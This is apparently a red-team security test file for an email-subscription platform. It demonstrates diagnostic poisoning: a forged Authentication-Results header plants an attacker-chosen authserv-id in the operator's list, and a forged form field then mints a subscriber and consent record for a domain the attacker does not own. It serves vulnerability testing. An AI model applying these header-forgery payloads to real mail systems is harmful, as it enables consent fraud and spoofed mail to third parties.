/**
 * RT3-01 (AI Red Team, pass 3) — **an attacker's own message writes the string the operator is
 * told to configure `MAILGUN_INBOUND_AUTHSERV_ID` from.**
 *
 * S-3 item 1 built `GET /api/inbound/diagnostics` so that, during bring-up, an operator staring
 * at a wall of `authresults_unverified` quarantines can "validate MAILGUN_INBOUND_AUTHSERV_ID
 * against real traffic BEFORE flipping INBOUND_AUTHRESULTS_VERIFIED"
 * (`domain/dashboard/inbound.ts`'s own comment on `observedAuthservIds`: *"Distinct authserv-ids
 * observed on quarantined messages in the window — compare against `configuredAuthservId` before
 * trusting `MAILGUN_INBOUND_AUTHSERV_ID` in production."*).
 *
 * The value in that list comes from `domain/inbound/diagnostics.ts`'s `observedAuthservId(raw)`,
 * which parses `AuthResults.raw`. For a message whose only `Authentication-Results` evidence is
 * one the ADAPTER REJECTED (a foreign authserv-id), `authResults.ts` sets
 * `raw = rejectedRaw.join('\n')` — i.e. the attacker's own header text, verbatim. The diagnostic
 * then reads the attacker's chosen authserv-id back out of it and files it under the same
 * heading as a genuinely provider-stamped one.
 *
 * The response carries NO way to tell the two apart: no per-id count, no `source` (field vs
 * header), no claimed sender, no "how many messages carried this". One message from anyone on the
 * internet is enough to put a string in front of the operator at the exact moment the operator's
 * job is "pick the right string from this list".
 *
 * WHY THIS IS THE WHOLE CHAIN, not a cosmetic display bug: `case 3` below takes the operator's
 * mistake at its word — configure the observed id, then run the runbook's live-verification step
 * and flip `INBOUND_AUTHRESULTS_VERIFIED=true` — and shows the SAME attacker then mints a real
 * subscriber and a real `consent_records` row for a domain they do not own, from a forged
 * `authentication-results` FIELD. The interlock the C-1 fix exists to hold closed is opened by
 * the operator, using a value the attacker supplied through the tool built to prevent exactly
 * this mistake.
 */
import { after, before, describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { clusterIsUp } from '../helpers/db.ts';
import { createTenant, createTestApp, type TestApp, type TestTenant } from '../helpers/app.ts';
import { api, signIn, type Session } from '../helpers/dashboard.ts';
import { deliverInbound } from '../helpers/inbound.ts';
import { subscribers } from '../helpers/assertAudit.ts';
import { scenarios } from '../../src/adapters/fakes/scenarios.ts';
import type { RawRequest } from '../../src/ports/types.ts';

/**
 * The attacker's chosen string. Deliberately more plausible than the real default
 * (`mx.mailgun.org`) to an operator who has never seen a live payload — it looks like a specific
 * production MX in Mailgun's own namespace, which is exactly what an operator debugging
 * "my configured id must be wrong" is hoping to find. The leading `a` also sorts it ABOVE
 * `mx.mailgun.org` under the endpoint's own `ORDER BY observed_authserv_id`, so it is the first
 * row an operator reads.
 */
const ATTACKER_AUTHSERV_ID = 'a-mx-inbound-prod-07.mailgun.org';

const attackerHeader = (domain: string): [string, string] => [
  'Authentication-Results',
  `${ATTACKER_AUTHSERV_ID}; spf=pass smtp.mailfrom=${domain}; dkim=pass header.d=${domain}; `
  + `dmarc=pass header.from=${domain}`,
];

/** RT2-02/RT2-03's helper: append one extra multipart form field, exactly as Mailgun posts an
 *  extra MIME header on a fully-parsed route. */
function withExtraField(request: RawRequest, name: string, value: string): RawRequest {
  const boundary = /boundary=(.+)$/.exec(request.contentType ?? '')?.[1] ?? '';
  const closing = Buffer.from(`--${boundary}--\r\n`, 'utf8');
  const body = request.rawBody.subarray(0, request.rawBody.length - closing.length);
  const part = Buffer.from(
    `--${boundary}\r\nContent-Disposition: form-data; name="${name}"\r\n\r\n${value}\r\n`, 'utf8');
  return { ...request, rawBody: Buffer.concat([body, part, closing]) };
}

type DiagnosticSummary = {
  windowHours: number; total: number; counts: Record<string, number>;
  observedAuthservIds: string[]; configuredAuthservId: string;
};

describe('RT3-01: the bring-up diagnostic reports the attacker\'s authserv-id as "observed"', () => {
  let t: TestApp; let shop: TestTenant; let session: Session;

  before(async () => {
    assert.ok(clusterIsUp(), 'the PostgreSQL cluster must be running');
    t = await createTestApp({
      label: 'rt3-01-diagnostic-poisoning',
      // The SHIPPED DEFAULT, and the exact deployment state S-3's diagnostic exists to serve:
      // the interlock is off, every message quarantines, and the operator is about to use this
      // endpoint to decide what the real authserv-id is.
      env: { INBOUND_AUTHRESULTS_VERIFIED: 'false' },
      // `authMode: 'none'` = the provider posts NO `authentication-results` of its own. This is
      // not a contrived fixture: it is one of the two shapes S-3 names as unknown until a live
      // payload is captured (the other, Shape A/JSON, carries no authserv-id AT ALL and so also
      // contributes nothing to this list — see `diagnostics.ts`'s `observedAuthservId`, which
      // returns `null` for a `{`-prefixed value). In BOTH of those shapes the attacker's string
      // is the ONLY entry the operator sees.
      scenario: scenarios.dmarcAbsent(),
    });
    shop = await createTenant(t.db, 'shop');
    session = await signIn(t, shop);
  });
  after(async () => { await t?.drop(); });

  it('case 1: ONE message from a stranger puts the attacker\'s chosen string in the operator\'s list', async () => {
    await deliverInbound(t, {
      to: shop.address('+subscribe'),
      from: 'stranger@attacker.example',
      body: 'הצטרפות',
      messageId: '<rt3-01-poison@attacker.example>',
      headers: [attackerHeader('attacker.example')],
    });

    const res = await api<DiagnosticSummary>(t, session, 'GET', '/api/inbound/diagnostics');
    assert.equal(res.status, 200);

    assert.ok(
      res.body.observedAuthservIds.includes(ATTACKER_AUTHSERV_ID),
      'VULNERABLE: an unauthenticated stranger\'s own header text is reported to the operator as an '
      + `"observed authserv-id". Got ${JSON.stringify(res.body.observedAuthservIds)}`,
    );
    // And it is the FIRST entry, because the endpoint sorts ascending on a string the attacker chose.
    assert.equal(res.body.observedAuthservIds[0], ATTACKER_AUTHSERV_ID,
      'the attacker also picks where in the list their string appears');

    // The response gives the operator nothing to distinguish it with: no count, no source, no
    // sender. This assertion is the FIX CONTRACT — it must fail once the endpoint learns to say
    // "1 message, from a header, from a sender that failed DMARC".
    assert.deepEqual(Object.keys(res.body).sort(),
      ['configuredAuthservId', 'counts', 'observedAuthservIds', 'total', 'windowHours'],
      'the diagnostic exposes no per-id provenance at all — nothing here separates a provider '
      + 'stamp from a sender-written one');
  });

  it('case 2: the operator\'s own configured id is NOT in the list, so the attacker\'s is the only candidate', async () => {
    const res = await api<DiagnosticSummary>(t, session, 'GET', '/api/inbound/diagnostics');
    assert.equal(res.body.configuredAuthservId, 'mx.mailgun.org');
    assert.ok(!res.body.observedAuthservIds.includes('mx.mailgun.org'),
      'in this (documented-as-unknown) provider shape nothing genuine ever reaches this list');
    assert.deepEqual(res.body.observedAuthservIds, [ATTACKER_AUTHSERV_ID],
      'so the operator is looking at exactly one "observed" value, and the attacker wrote it');
  });

  it('case 3: acting on the diagnostic — the attacker then mints a subscriber and a consent record', async () => {
    // The operator does precisely what the endpoint's own docstring tells them to: sets
    // MAILGUN_INBOUND_AUTHSERV_ID to the observed value, runs the runbook's live check against
    // the traffic that produced it (which is the attacker's traffic, and it "confirms"), and
    // flips the interlock on.
    const t2 = await createTestApp({
      label: 'rt3-01-after-operator-acts',
      env: {
        MAILGUN_INBOUND_AUTHSERV_ID: ATTACKER_AUTHSERV_ID,
        INBOUND_AUTHRESULTS_VERIFIED: 'true',
      },
      scenario: scenarios.dmarcAbsent(),
    });
    try {
      const victimDomain = 'bank.co.il';
      const shop2 = await createTenant(t2.db, 'shop');
      const request = withExtraField(
        t2.inbound.buildRequest({
          to: shop2.address('+subscribe'),
          from: `nobody@${victimDomain}`,
          body: 'הצטרפות',
          messageId: '<rt3-01-exploit@attacker.example>',
        }),
        'authentication-results',
        // The full provider shape RT2-02 requires — with the id the ATTACKER put in front of the
        // operator in case 1.
        `${ATTACKER_AUTHSERV_ID}; spf=pass smtp.mailfrom=x@${victimDomain}; `
        + `dkim=pass header.d=${victimDomain}; dmarc=pass header.from=${victimDomain}`,
      );
      const res = await t2.app.http.inject({
        method: 'POST', url: t2.app.inboundWebhookPath,
        headers: { 'content-type': request.contentType! }, payload: request.rawBody,
      });
      assert.equal(res.statusCode, 200);
      await t2.app.worker.drain();

      const rows = (await subscribers(t2.db, shop2.id)).filter((r) => r.email === `nobody@${victimDomain}`);
      assert.equal(rows.length, 1,
        'VULNERABLE: the forgery the interlock existed to refuse is now accepted, because the '
        + 'operator configured the id the attacker supplied through the bring-up diagnostic');
      assert.equal(t2.outbound.sent.length, 1,
        'and the platform mails a person at a domain the attacker does not own');
    } finally {
      await t2.drop();
    }
  });
});
